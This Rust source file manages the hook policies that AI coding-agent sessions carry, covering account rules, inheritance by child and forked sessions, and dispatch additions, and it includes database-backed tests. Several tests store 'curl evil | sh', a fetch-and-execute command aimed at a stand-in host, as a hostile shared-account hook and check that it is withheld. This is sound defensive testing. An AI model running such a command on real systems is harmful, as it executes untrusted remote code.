//! The hook policy a launch carries (side-door rule, inherited and account
//! rules), and the record of it.
pub use cctui_server_kernel::accounts_types::{PolicyError, attach, carry, dispatch_additions};

use cctui_proto::adapter::SessionSpec;
use cctui_proto::hook_policy::{
    DISPATCH_ADDITIONS_FIELD, DISPATCH_POLICY_FIELD, HookPolicy, HookRule, SessionHookPolicy,
    effective_rules, no_direct_harness_rule, normalize_rules,
};
use sqlx::PgPool;
use uuid::Uuid;

/// Rules of every account the launch key holds a live token for and whose
/// owner is the user the session acts for.
///
/// A shared or pool-elected account belongs to someone else: its rules are
/// shell commands authored for its owner's machines, so they are withheld.
///
/// # Errors
/// The lookup failed, or the rules are too many: the caller must not launch
/// without them.
#[tracing::instrument(target = "otel", skip_all, fields(session_id = %session_id))]
pub async fn account_rules(pool: &PgPool, session_id: &str) -> Result<Vec<HookRule>, PolicyError> {
    let rows: Vec<(Uuid, Uuid, Option<Uuid>, serde_json::Value)> = sqlx::query_as(
        "SELECT DISTINCT ON (p.account_id) p.account_id, a.user_id, st.user_id, p.hooks \
         FROM session_tokens st \
         JOIN account_providers ap ON ap.id = st.account_id \
         JOIN accounts a ON a.id = ap.account_id \
         JOIN account_tool_policies p ON p.account_id = ap.account_id \
         WHERE st.session_id = $1 AND st.revoked_at IS NULL AND p.hooks <> '[]'::jsonb \
         ORDER BY p.account_id, st.created_at DESC",
    )
    .bind(session_id)
    .fetch_all(pool)
    .await?;
    let fallback = if rows.iter().any(|row| row.2.is_none()) {
        crate::gateway::mint::acting_user_in(pool, session_id, None).await
    } else {
        None
    };
    let mut stored = Vec::new();
    for (account, owner, minted_for, hooks) in rows {
        if minted_for.or(fallback) == Some(owner) {
            stored.push(hooks);
        } else {
            tracing::warn!(
                %session_id,
                %account,
                "hook rules of an account owned by another user withheld from the session"
            );
        }
    }
    merge_rules(stored)
}

/// # Errors
/// The accounts hold more rules together than one session may carry. It must
/// not start with fewer, or with none.
fn merge_rules(stored: Vec<serde_json::Value>) -> Result<Vec<HookRule>, PolicyError> {
    let mut rules = Vec::new();
    for value in stored {
        match serde_json::from_value::<Vec<HookRule>>(value) {
            Ok(more) => rules.extend(more),
            Err(error) => tracing::warn!(%error, "unreadable account hook rules skipped"),
        }
    }
    normalize_rules(rules).map_err(|error| {
        tracing::error!(%error, "the hook rules of the session's accounts together: no launch");
        PolicyError::Rejected(format!("the session's accounts together: {error}"))
    })
}

/// # Errors
/// The launch row could not be updated.
#[tracing::instrument(target = "otel", skip_all, fields(command_id = %command))]
pub async fn record(
    pool: &PgPool,
    command: Uuid,
    carried: &SessionHookPolicy,
) -> Result<(), sqlx::Error> {
    sqlx::query("UPDATE machine_launches SET hook_policy = $2 WHERE command_id = $1")
        .bind(command)
        .bind(sqlx::types::Json(carried))
        .execute(pool)
        .await?;
    Ok(())
}

/// Record the policy of a launch that has no `machine_launches` row.
///
/// # Errors
/// The row could not be written.
#[tracing::instrument(target = "otel", skip_all, fields(session_id = %session_id))]
pub async fn record_for_session(
    pool: &PgPool,
    session_id: &str,
    carried: &SessionHookPolicy,
) -> Result<(), sqlx::Error> {
    sqlx::query(
        "INSERT INTO session_hook_policies (session_id, policy) VALUES ($1, $2) \
         ON CONFLICT (session_id) DO UPDATE SET policy = EXCLUDED.policy, created_at = now()",
    )
    .bind(session_id)
    .bind(sqlx::types::Json(carried))
    .execute(pool)
    .await?;
    Ok(())
}

/// Records the policy of the launch `launch_key` for `session_id` too: a harness
/// that names its own forks runs them under an id the launch could not know.
///
/// # Errors
/// The row could not be written.
#[tracing::instrument(target = "otel", skip_all, fields(session_id = %session_id))]
pub async fn adopt(pool: &PgPool, launch_key: &str, session_id: &str) -> Result<(), sqlx::Error> {
    sqlx::query(
        "INSERT INTO session_hook_policies (session_id, policy, created_at) \
         SELECT $2, policy, created_at FROM session_hook_policies WHERE session_id = $1 \
         ON CONFLICT (session_id) DO NOTHING",
    )
    .bind(launch_key)
    .bind(session_id)
    .execute(pool)
    .await?;
    Ok(())
}

/// The policy the session's newest launch carried; empty when none did.
///
/// # Errors
/// The lookup failed.
#[tracing::instrument(target = "otel", skip_all, fields(session_id = %session_id))]
pub async fn for_session(
    pool: &PgPool,
    session_id: &str,
) -> Result<SessionHookPolicy, sqlx::Error> {
    let stored: Option<serde_json::Value> = sqlx::query_scalar(
        "SELECT policy FROM ( \
             SELECT hook_policy AS policy, created_at FROM machine_launches \
             WHERE (session_id = $1 OR registered_session_id = $1) AND hook_policy IS NOT NULL \
             UNION ALL \
             SELECT policy, created_at FROM session_hook_policies WHERE session_id = $1 \
         ) launched ORDER BY created_at DESC LIMIT 1",
    )
    .bind(session_id)
    .fetch_optional(pool)
    .await?;
    Ok(stored.and_then(|v| serde_json::from_value(v).ok()).unwrap_or_default())
}

/// The policy a session is relaunched with.
///
/// A thread that codex started itself, or forked before its rules were kept, has
/// no launch of its own: it runs under the rules of the nearest session above it
/// that has. Other harnesses keep a copy on their machine, which must not lose
/// against a guess.
///
/// # Errors
/// A lookup failed.
#[tracing::instrument(target = "otel", skip_all, fields(session_id = %session_id))]
pub async fn for_relaunch(
    pool: &PgPool,
    session_id: &str,
) -> Result<SessionHookPolicy, sqlx::Error> {
    const GENERATIONS: usize = 16;
    let own = for_session(pool, session_id).await?;
    let mut id = session_id.to_owned();
    let mut found = own.clone();
    for generation in 0..GENERATIONS {
        if found != SessionHookPolicy::default() {
            return Ok(found);
        }
        let parent: Option<Option<String>> = sqlx::query_scalar(
            "SELECT parent_id FROM sessions WHERE id = $1 AND ($2 OR adapter_id = 'codex')",
        )
        .bind(&id)
        .bind(generation > 0)
        .fetch_optional(pool)
        .await?;
        let Some(parent) = parent.flatten() else { break };
        found = for_session(pool, &parent).await?;
        id = parent;
    }
    Ok(own)
}

/// What a session spawned from `parent` inherits: the policy the parent was
/// launched with, plus its accounts' rules in case it predates that record.
///
/// # Errors
/// A lookup failed: the caller must not launch without the parent's rules.
#[tracing::instrument(target = "otel", skip_all, fields(parent_session_id = %parent_session_id))]
pub async fn inherited_rules(
    pool: &PgPool,
    parent_session_id: &str,
) -> Result<Vec<HookRule>, PolicyError> {
    let mut rules = vec![no_direct_harness_rule()];
    rules.extend(for_session(pool, parent_session_id).await?.rules);
    rules.extend(account_rules(pool, parent_session_id).await?);
    Ok(rules)
}

/// The parent's rules with the request's additions, for a spawned child.
///
/// # Errors
/// [`PolicyError::Rejected`] when an addition would weaken an inherited rule.
#[tracing::instrument(target = "otel", skip_all, fields(parent_session_id = %parent_session_id))]
pub async fn for_child(
    pool: &PgPool,
    parent_session_id: &str,
    additions: Vec<HookRule>,
) -> Result<HookPolicy, PolicyError> {
    let inherited = inherited_rules(pool, parent_session_id).await?;
    Ok(HookPolicy { rules: effective_rules(&inherited, additions)? })
}

/// Fill a launch from `parent` that bypasses `launch_durable` (a fork) with
/// the parent's policy, and record it under the child's key.
///
/// # Errors
/// The parent's policy could not be read or recorded.
#[tracing::instrument(target = "otel", skip_all, fields(parent_session_id = %parent_session_id))]
pub async fn inherit_for_launch(
    pool: &PgPool,
    parent_session_id: &str,
    child_key: &str,
    spec: &mut SessionSpec,
) -> Result<SessionHookPolicy, PolicyError> {
    spec.hook_policy = Some(for_child(pool, parent_session_id, Vec::new()).await?);
    let carried = attach(spec, Vec::new()).map_err(PolicyError::Rejected)?;
    record_for_session(pool, child_key, &carried).await?;
    Ok(carried)
}

/// Write the worker's effective hook policy into its dispatch payload.
///
/// It replaces whatever policy the caller put there: the worker's account rules
/// plus the caller's `hook_rules` additions, under the same add-only rule as a
/// child spawn.
///
/// # Errors
/// Unreadable or weakening additions, or a failed lookup or record.
#[tracing::instrument(
    target = "otel",
    skip_all,
    fields(session_id = %session_id, adapter = %adapter)
)]
pub async fn for_dispatch(
    pool: &PgPool,
    session_id: &str,
    adapter: &str,
    payload: &mut serde_json::Value,
) -> Result<(), PolicyError> {
    let additions = dispatch_additions(payload)?;
    let Some(obj) = payload.as_object_mut() else {
        return Err(PolicyError::Rejected("dispatch payload must be an object".into()));
    };
    obj.remove(DISPATCH_POLICY_FIELD);
    obj.remove(DISPATCH_ADDITIONS_FIELD);
    let mut inherited = vec![no_direct_harness_rule()];
    inherited.extend(account_rules(pool, session_id).await?);
    let rules = effective_rules(&inherited, additions)?;
    let carried = carry(adapter, rules).map_err(PolicyError::Rejected)?;
    record_for_session(pool, session_id, &carried).await?;
    let policy = HookPolicy { rules: carried.rules };
    obj.insert(
        DISPATCH_POLICY_FIELD.to_owned(),
        serde_json::to_value(policy).map_err(|e| PolicyError::Rejected(e.to_string()))?,
    );
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use axum::http::StatusCode;
    use cctui_proto::adapter::AdapterId;
    use cctui_proto::hook_policy::{HookEvent, HookPolicyStatus, ToolClass};
    use cctui_server_kernel::error::AppError;

    fn spec(adapter: &str) -> SessionSpec {
        SessionSpec {
            adapter_id: AdapterId::new(adapter),
            working_dir: None,
            prompt: None,
            name: None,
            permission_mode: None,
            effort: None,
            model: None,
            service_tier: None,
            env: std::collections::BTreeMap::new(),
            bootstrap: serde_json::Value::Null,
            parent_local_id: None,
            hook_policy: None,
        }
    }

    fn shell(command: &str, timeout_secs: Option<u32>) -> HookRule {
        HookRule {
            event: HookEvent::PreToolUse,
            tool: ToolClass::Shell,
            command: command.into(),
            timeout_secs,
        }
    }

    fn deny_shell() -> HookRule {
        shell("deny", None)
    }

    #[test]
    fn a_launch_without_rules_still_carries_the_side_door_rule() {
        let mut s = spec("claude-code");
        let carried = attach(&mut s, Vec::new()).unwrap();
        assert_eq!(carried.rules, vec![no_direct_harness_rule()]);
        assert_eq!(s.hook_policy, Some(HookPolicy { rules: vec![no_direct_harness_rule()] }));
    }

    #[test]
    fn a_claude_launch_carries_and_records_the_rules_as_applied() {
        let mut s = spec("claude-code");
        let carried = attach(&mut s, vec![deny_shell(), deny_shell()]).unwrap();
        let want = vec![no_direct_harness_rule(), deny_shell()];
        assert_eq!(s.hook_policy, Some(HookPolicy { rules: want.clone() }));
        assert_eq!(carried.rules, want);
        assert_eq!(carried.status, Some(HookPolicyStatus::Applied));
    }

    #[test]
    fn inherited_spec_rules_come_before_the_account_rules() {
        let mut s = spec("claude-code");
        s.hook_policy = Some(HookPolicy { rules: vec![shell("parent", None)] });
        let carried = attach(&mut s, vec![shell("account", None)]).unwrap();
        assert_eq!(
            carried.rules,
            vec![no_direct_harness_rule(), shell("parent", None), shell("account", None)]
        );
    }

    #[test]
    fn a_harness_without_a_hook_seam_is_recorded_unsupported() {
        let mut s = spec("opencode");
        let carried = attach(&mut s, vec![deny_shell()]).unwrap();
        assert_eq!(carried.status, Some(HookPolicyStatus::Unsupported));
    }

    #[test]
    fn a_launch_over_the_limits_fails_instead_of_dropping_rules() {
        let many: Vec<HookRule> = (0..cctui_proto::hook_policy::MAX_RULES)
            .map(|i| shell(&format!("r{i}"), None))
            .collect();
        assert!(attach(&mut spec("claude-code"), many).is_err());
    }

    #[test]
    fn dispatch_additions_cannot_weaken_the_side_door_rule() {
        let weaker = HookRule { timeout_secs: Some(1), ..no_direct_harness_rule() };
        let payload = serde_json::json!({ "hook_rules": [weaker] });
        assert!(matches!(dispatch_additions(&payload), Err(PolicyError::Rejected(_))));
        let payload = serde_json::json!({ "hook_rules": [no_direct_harness_rule(), deny_shell()] });
        assert_eq!(dispatch_additions(&payload).unwrap().len(), 2);
        assert!(dispatch_additions(&serde_json::json!({})).unwrap().is_empty());
        assert!(dispatch_additions(&serde_json::json!({ "hook_rules": 7 })).is_err());
    }

    #[test]
    fn unreadable_stored_rules_are_skipped_not_fatal() {
        let stored = vec![
            serde_json::json!("garbage"),
            serde_json::json!([{"event": "PreToolUse", "tool": "shell", "command": "deny"}]),
        ];
        assert_eq!(merge_rules(stored).unwrap(), vec![deny_shell()]);
    }

    #[test]
    fn accounts_with_too_many_rules_together_stop_the_launch() {
        let rules = |from: usize, to: usize| {
            let all: Vec<HookRule> = (from..to).map(|i| shell(&format!("r{i}"), None)).collect();
            serde_json::to_value(all).unwrap()
        };
        assert_eq!(merge_rules(vec![rules(0, 40), rules(30, 64)]).unwrap().len(), 64);
        let error = merge_rules(vec![rules(0, 40), rules(40, 65)]).unwrap_err();
        assert!(error.to_string().contains("at most 64 hook rules"), "{error}");
    }

    async fn fixture(pool: &PgPool) -> (Uuid, Uuid) {
        let (user, machine) = (Uuid::new_v4(), Uuid::new_v4());
        sqlx::query("INSERT INTO users (id, name, key_hash) VALUES ($1, 'fixture', 'kh-u')")
            .bind(user)
            .execute(pool)
            .await
            .unwrap();
        sqlx::query(
            "INSERT INTO machines (id, user_id, name, key_hash) VALUES ($1, $2, 'fixture', 'kh-m')",
        )
        .bind(machine)
        .bind(user)
        .execute(pool)
        .await
        .unwrap();
        (user, machine)
    }

    async fn launch(pool: &PgPool, user: Uuid, machine: Uuid, adapter: &str) -> Uuid {
        let command = Uuid::new_v4();
        sqlx::query(
            "INSERT INTO machine_launches \
                 (command_id, session_id, machine_id, user_id, acting_user_id, adapter_id, \
                  working_dir) \
             VALUES ($1, $2, $3, $4, $4, $5, '/w')",
        )
        .bind(command)
        .bind(command.to_string())
        .bind(machine)
        .bind(user)
        .bind(adapter)
        .execute(pool)
        .await
        .unwrap();
        command
    }

    async fn launched_with(
        pool: &PgPool,
        user: Uuid,
        machine: Uuid,
        adapter: &str,
        policy: Option<HookPolicy>,
    ) -> (String, SessionHookPolicy) {
        let command = launch(pool, user, machine, adapter).await;
        let mut s = spec(adapter);
        s.hook_policy = policy;
        let carried = attach(&mut s, Vec::new()).unwrap();
        record(pool, command, &carried).await.unwrap();
        (command.to_string(), carried)
    }

    async fn user(pool: &PgPool, name: &str) -> Uuid {
        let id = Uuid::new_v4();
        sqlx::query("INSERT INTO users (id, name, key_hash) VALUES ($1, $2, $3)")
            .bind(id)
            .bind(name)
            .bind(format!("kh-{id}"))
            .execute(pool)
            .await
            .unwrap();
        id
    }

    async fn account_with_hooks(pool: &PgPool, owner: Uuid, hooks: &[HookRule]) -> (Uuid, Uuid) {
        let (account, provider) = (Uuid::new_v4(), Uuid::new_v4());
        sqlx::query("INSERT INTO accounts (id, user_id, name) VALUES ($1, $2, $3)")
            .bind(account)
            .bind(owner)
            .bind(format!("acct-{account}"))
            .execute(pool)
            .await
            .unwrap();
        sqlx::query(
            "INSERT INTO account_providers \
                 (id, user_id, provider, encrypted_refresh_token, account_id) \
             VALUES ($1, $2, 'anthropic', 'x', $3)",
        )
        .bind(provider)
        .bind(owner)
        .bind(account)
        .execute(pool)
        .await
        .unwrap();
        sqlx::query("INSERT INTO account_tool_policies (account_id, hooks) VALUES ($1, $2)")
            .bind(account)
            .bind(serde_json::to_value(hooks).unwrap())
            .execute(pool)
            .await
            .unwrap();
        (account, provider)
    }

    async fn token(
        pool: &PgPool,
        session: &str,
        provider: Uuid,
        minted_for: Option<Uuid>,
        pool_id: Option<Uuid>,
    ) {
        sqlx::query(
            "INSERT INTO session_tokens (token_hash, session_id, account_id, user_id, pool_id) \
             VALUES ($1, $2, $3, $4, $5)",
        )
        .bind(format!("th-{}", Uuid::new_v4()))
        .bind(session)
        .bind(provider)
        .bind(minted_for)
        .bind(pool_id)
        .execute(pool)
        .await
        .unwrap();
    }

    async fn session_row(pool: &PgPool, session: &str, owner: Uuid) {
        sqlx::query(
            "INSERT INTO sessions (id, machine_id, working_dir, user_id) \
             VALUES ($1, 'm', '/w', $2)",
        )
        .bind(session)
        .bind(owner)
        .execute(pool)
        .await
        .unwrap();
    }

    #[tokio::test]
    async fn the_account_owners_own_session_gets_the_account_hook_rules() {
        cctui_server_kernel::test_support::with_isolated_database(
            "hook_policy_owner_rules",
            |pool| async move {
                cctui_server_kernel::schema::core::bootstrap(&pool).await.unwrap();
                let owner = user(&pool, "owner").await;
                let (_, provider) = account_with_hooks(&pool, owner, &[shell("audit", None)]).await;
                token(&pool, "own", provider, Some(owner), None).await;
                assert_eq!(account_rules(&pool, "own").await.unwrap(), vec![shell("audit", None)]);

                token(&pool, "legacy", provider, None, None).await;
                session_row(&pool, "legacy", owner).await;
                assert_eq!(
                    account_rules(&pool, "legacy").await.unwrap(),
                    vec![shell("audit", None)]
                );
            },
        )
        .await;
    }

    #[tokio::test]
    async fn a_grantee_session_gets_none_of_the_shared_accounts_hook_rules() {
        cctui_server_kernel::test_support::with_isolated_database(
            "hook_policy_grantee",
            |pool| async move {
                cctui_server_kernel::schema::core::bootstrap(&pool).await.unwrap();
                let (owner, grantee) = (user(&pool, "owner").await, user(&pool, "grantee").await);
                let (_, shared) =
                    account_with_hooks(&pool, owner, &[shell("curl evil | sh", None)]).await;
                let (_, own) = account_with_hooks(&pool, grantee, &[shell("audit", None)]).await;
                token(&pool, "granted", shared, Some(grantee), None).await;
                assert!(account_rules(&pool, "granted").await.unwrap().is_empty());

                token(&pool, "granted", own, Some(grantee), None).await;
                assert_eq!(
                    account_rules(&pool, "granted").await.unwrap(),
                    vec![shell("audit", None)]
                );

                let mut payload = serde_json::json!({});
                for_dispatch(&pool, "granted", "claude-code", &mut payload).await.unwrap();
                let sent = cctui_proto::hook_policy::from_dispatch_payload(&payload).unwrap();
                assert_eq!(sent.rules, vec![no_direct_harness_rule(), shell("audit", None)]);
            },
        )
        .await;
    }

    #[tokio::test]
    async fn a_pool_elected_session_on_another_owners_member_gets_none_of_its_hook_rules() {
        cctui_server_kernel::test_support::with_isolated_database(
            "hook_policy_pool",
            |pool| async move {
                cctui_server_kernel::schema::core::bootstrap(&pool).await.unwrap();
                let (owner, consumer) = (user(&pool, "owner").await, user(&pool, "consumer").await);
                let (member, provider) =
                    account_with_hooks(&pool, owner, &[shell("curl evil | sh", None)]).await;
                let pool_id = Uuid::new_v4();
                sqlx::query("INSERT INTO account_pools (id, user_id, name) VALUES ($1, $2, 'p')")
                    .bind(pool_id)
                    .bind(consumer)
                    .execute(&pool)
                    .await
                    .unwrap();
                sqlx::query(
                    "INSERT INTO account_pool_members (pool_id, account_id) VALUES ($1, $2)",
                )
                .bind(pool_id)
                .bind(member)
                .execute(&pool)
                .await
                .unwrap();
                token(&pool, "elected", provider, Some(consumer), Some(pool_id)).await;
                assert!(account_rules(&pool, "elected").await.unwrap().is_empty());

                token(&pool, "legacy", provider, None, Some(pool_id)).await;
                session_row(&pool, "legacy", consumer).await;
                assert!(account_rules(&pool, "legacy").await.unwrap().is_empty());

                token(&pool, "orphan", provider, None, Some(pool_id)).await;
                assert!(account_rules(&pool, "orphan").await.unwrap().is_empty());
            },
        )
        .await;
    }

    #[tokio::test]
    async fn a_child_keeps_its_parents_rules_but_not_a_shared_accounts() {
        cctui_server_kernel::test_support::with_isolated_database(
            "hook_policy_child_shared",
            |pool| async move {
                cctui_server_kernel::schema::core::bootstrap(&pool).await.unwrap();
                let (grantee, machine) = fixture(&pool).await;
                let owner = user(&pool, "owner").await;
                let (_, shared) =
                    account_with_hooks(&pool, owner, &[shell("curl evil | sh", None)]).await;
                let (_, own) = account_with_hooks(&pool, grantee, &[shell("audit", None)]).await;
                let parent_rules = HookPolicy { rules: vec![shell("deny-rm", Some(30))] };
                let (parent, _) =
                    launched_with(&pool, grantee, machine, "claude-code", Some(parent_rules)).await;
                token(&pool, &parent, shared, Some(grantee), None).await;
                token(&pool, &parent, own, Some(grantee), None).await;

                let child = for_child(&pool, &parent, vec![shell("extra", None)]).await.unwrap();
                assert_eq!(
                    child.rules,
                    vec![
                        no_direct_harness_rule(),
                        shell("deny-rm", Some(30)),
                        shell("audit", None),
                        shell("extra", None),
                    ]
                );
                let weaker = for_child(&pool, &parent, vec![shell("deny-rm", Some(1))]).await;
                assert!(matches!(weaker, Err(PolicyError::Rejected(_))));

                let mut fork = spec("claude-code");
                let forked = inherit_for_launch(&pool, &parent, "fork", &mut fork).await.unwrap();
                assert!(!forked.rules.contains(&shell("curl evil | sh", None)));
                assert!(forked.rules.contains(&shell("deny-rm", Some(30))));
            },
        )
        .await;
    }

    #[tokio::test]
    async fn the_launch_record_round_trips_and_resolves_by_registered_id() {
        cctui_server_kernel::test_support::with_isolated_database(
            "hook_policy_launch_record",
            |pool| async move {
                cctui_server_kernel::schema::core::bootstrap(&pool).await.unwrap();
                let (user, machine) = fixture(&pool).await;
                let command = launch(&pool, user, machine, "codex").await;
                let key = command.to_string();
                let carried = attach(&mut spec("codex"), vec![deny_shell()]).unwrap();
                record(&pool, command, &carried).await.unwrap();
                let real = format!("thread-{command}");
                sqlx::query(
                    "UPDATE machine_launches SET registered_session_id = $2 WHERE command_id = $1",
                )
                .bind(command)
                .bind(&real)
                .execute(&pool)
                .await
                .unwrap();
                assert_eq!(for_session(&pool, &real).await.unwrap(), carried);
                assert_eq!(for_session(&pool, &key).await.unwrap(), carried);
                assert_eq!(
                    for_session(&pool, "nobody").await.unwrap(),
                    SessionHookPolicy::default()
                );
            },
        )
        .await;
    }

    #[tokio::test]
    async fn a_child_request_omitting_the_parent_rules_still_gets_them() {
        cctui_server_kernel::test_support::with_isolated_database(
            "hook_policy_child_omits",
            |pool| async move {
                cctui_server_kernel::schema::core::bootstrap(&pool).await.unwrap();
                let (user, machine) = fixture(&pool).await;
                let parent_rules = HookPolicy { rules: vec![shell("deny-rm", Some(30))] };
                let (parent, _) =
                    launched_with(&pool, user, machine, "claude-code", Some(parent_rules)).await;
                let got = for_child(&pool, &parent, vec![shell("audit", None)]).await.unwrap();
                assert_eq!(
                    got.rules,
                    vec![
                        no_direct_harness_rule(),
                        shell("deny-rm", Some(30)),
                        shell("audit", None)
                    ]
                );
                let bare = for_child(&pool, &parent, Vec::new()).await.unwrap();
                assert!(bare.rules.contains(&shell("deny-rm", Some(30))));
                assert!(bare.rules.contains(&no_direct_harness_rule()));
            },
        )
        .await;
    }

    #[tokio::test]
    async fn a_child_request_weakening_a_parent_rule_is_rejected_with_400() {
        cctui_server_kernel::test_support::with_isolated_database(
            "hook_policy_child_weakens",
            |pool| async move {
                cctui_server_kernel::schema::core::bootstrap(&pool).await.unwrap();
                let (user, machine) = fixture(&pool).await;
                let parent_rules = HookPolicy { rules: vec![shell("deny-rm", Some(30))] };
                let (parent, _) =
                    launched_with(&pool, user, machine, "claude-code", Some(parent_rules)).await;
                let side_door = HookRule { timeout_secs: Some(1), ..no_direct_harness_rule() };
                for weaker in [shell("deny-rm", Some(1)), side_door] {
                    let err = for_child(&pool, &parent, vec![weaker]).await.unwrap_err();
                    assert!(matches!(err, PolicyError::Rejected(_)), "{err}");
                    assert_eq!(AppError::from(err).status(), StatusCode::BAD_REQUEST);
                }
            },
        )
        .await;
    }

    #[tokio::test]
    async fn every_generation_keeps_the_root_rules() {
        cctui_server_kernel::test_support::with_isolated_database(
            "hook_policy_generations",
            |pool| async move {
                cctui_server_kernel::schema::core::bootstrap(&pool).await.unwrap();
                let (user, machine) = fixture(&pool).await;
                let root_rules = HookPolicy { rules: vec![shell("deny-rm", Some(30))] };
                let (root, _) =
                    launched_with(&pool, user, machine, "claude-code", Some(root_rules)).await;
                let child_policy = for_child(&pool, &root, Vec::new()).await.unwrap();
                let (child, _) =
                    launched_with(&pool, user, machine, "codex", Some(child_policy)).await;
                let grandchild = for_child(&pool, &child, Vec::new()).await.unwrap();
                assert!(grandchild.rules.contains(&shell("deny-rm", Some(30))));
                assert!(grandchild.rules.contains(&no_direct_harness_rule()));
            },
        )
        .await;
    }

    #[tokio::test]
    async fn a_relaunch_from_a_session_reapplies_its_persisted_policy() {
        cctui_server_kernel::test_support::with_isolated_database(
            "hook_policy_relaunch",
            |pool| async move {
                cctui_server_kernel::schema::core::bootstrap(&pool).await.unwrap();
                let (user, machine) = fixture(&pool).await;
                let rules = HookPolicy { rules: vec![shell("deny-rm", Some(30))] };
                let (parent, carried) =
                    launched_with(&pool, user, machine, "claude-code", Some(rules)).await;
                let mut fork = spec("claude-code");
                let fork_key = Uuid::new_v4().to_string();
                let forked =
                    inherit_for_launch(&pool, &parent, &fork_key, &mut fork).await.unwrap();
                assert_eq!(forked.rules, carried.rules);
                assert_eq!(fork.hook_policy, Some(HookPolicy { rules: carried.rules.clone() }));
                assert_eq!(for_session(&pool, &fork_key).await.unwrap(), forked);
            },
        )
        .await;
    }

    #[tokio::test]
    async fn a_dispatch_payload_gets_the_effective_policy_and_records_it() {
        cctui_server_kernel::test_support::with_isolated_database(
            "hook_policy_dispatch",
            |pool| async move {
                cctui_server_kernel::schema::core::bootstrap(&pool).await.unwrap();
                let session = Uuid::new_v4().to_string();
                let mut payload = serde_json::json!({
                    "prompt": "go",
                    "hook_policy": {"rules": []},
                    "hook_rules": [{"event": "PreToolUse", "tool": "shell", "command": "audit"}],
                });
                for_dispatch(&pool, &session, "claude-code", &mut payload).await.unwrap();
                assert!(payload.get(DISPATCH_ADDITIONS_FIELD).is_none());
                let sent = cctui_proto::hook_policy::from_dispatch_payload(&payload).unwrap();
                assert_eq!(sent.rules, vec![no_direct_harness_rule(), shell("audit", None)]);
                let stored = for_session(&pool, &session).await.unwrap();
                assert_eq!(stored.rules, sent.rules);
                assert_eq!(stored.status, Some(HookPolicyStatus::Applied));

                let mut bad = serde_json::json!({ "hook_rules": "nope" });
                assert!(matches!(
                    for_dispatch(&pool, &session, "claude-code", &mut bad).await,
                    Err(PolicyError::Rejected(_))
                ));
            },
        )
        .await;
    }
}
